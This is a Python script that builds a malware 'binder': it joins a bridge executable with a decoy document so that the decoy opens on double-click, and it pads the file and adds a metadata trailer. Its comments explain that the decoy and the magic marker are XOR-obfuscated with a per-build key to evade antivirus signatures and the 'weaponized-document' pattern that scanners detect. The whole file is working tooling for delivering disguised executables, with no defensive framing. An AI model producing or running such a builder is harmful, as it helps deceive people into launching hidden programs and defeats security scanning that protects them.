#!/usr/bin/env python3
"""append_binder_meta.py — package a bridge exe into a binder.

Layout: [bridge PE][decoy bytes][zero padding][BinderMeta 560 bytes]
  meta = "BINDBIND" + u64 decoyOffset + u64 decoySize + u64 res + u64 res
         + decoyName (utf-16-le, MAX_PATH wchar space)

The bridge reads the meta from its own tail at runtime (see
src/binder/binder_main.cpp). Decoy is capped at 64 MB — the runtime ceiling.

Usage:
  python tools/append_binder_meta.py --bridge bridge.exe --decoy doc.docx \
      --out binder.exe [--pad 256000]
"""

import argparse
import os
import random
import struct

META_SIZE = 560
MAX_DECOY_BYTES = 64 * 1024 * 1024


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--bridge", required=True, help="compiled bridge exe")
    ap.add_argument("--decoy", required=True, help="document that opens on double-click")
    ap.add_argument("--out", required=True)
    ap.add_argument("--pad", type=int, default=0, help="zero padding between decoy and meta")
    args = ap.parse_args()

    bridge = open(args.bridge, "rb").read()
    decoy = open(args.decoy, "rb").read()
    if len(decoy) > MAX_DECOY_BYTES:
        raise SystemExit(f"[!] decoy too large: {len(decoy)} > {MAX_DECOY_BYTES}")

    decoy_off = len(bridge)
    decoy_name = os.path.basename(args.decoy)

    # Magic is stored obfuscated (the bridge compares it raw): a plain
    # "BINDBIND" in the overlay is a free signature for scanners.
    # Decoy is stored XOR'd under a per-build key (reserved0): raw PDF/OLE
    # bytes embedded in a PE are the weaponized-document shape scanners key
    # on. The bridge decodes it before writing the file.
    xor_key = random.randrange(1, 256)
    decoy = bytes(b ^ xor_key for b in decoy)
    meta = bytes(b ^ 0x5A for b in b"BINDBIND") + struct.pack("<QQQQ", decoy_off, len(decoy), xor_key, 0)
    encoded = decoy_name.encode("utf-16-le")[:518]
    meta += encoded + b"\x00" * (520 - len(encoded))
    assert len(meta) == META_SIZE, f"meta size {len(meta)} != {META_SIZE}"

    padding = b"\x00" * max(0, args.pad)

    with open(args.out, "wb") as f:
        f.write(bridge)
        f.write(decoy)
        f.write(padding)
        f.write(meta)
    print(f"[+] {args.out}: {os.path.getsize(args.out)} bytes "
          f"(bridge {len(bridge)}, decoy {len(decoy)}, pad {len(padding)})")


if __name__ == "__main__":
    main()
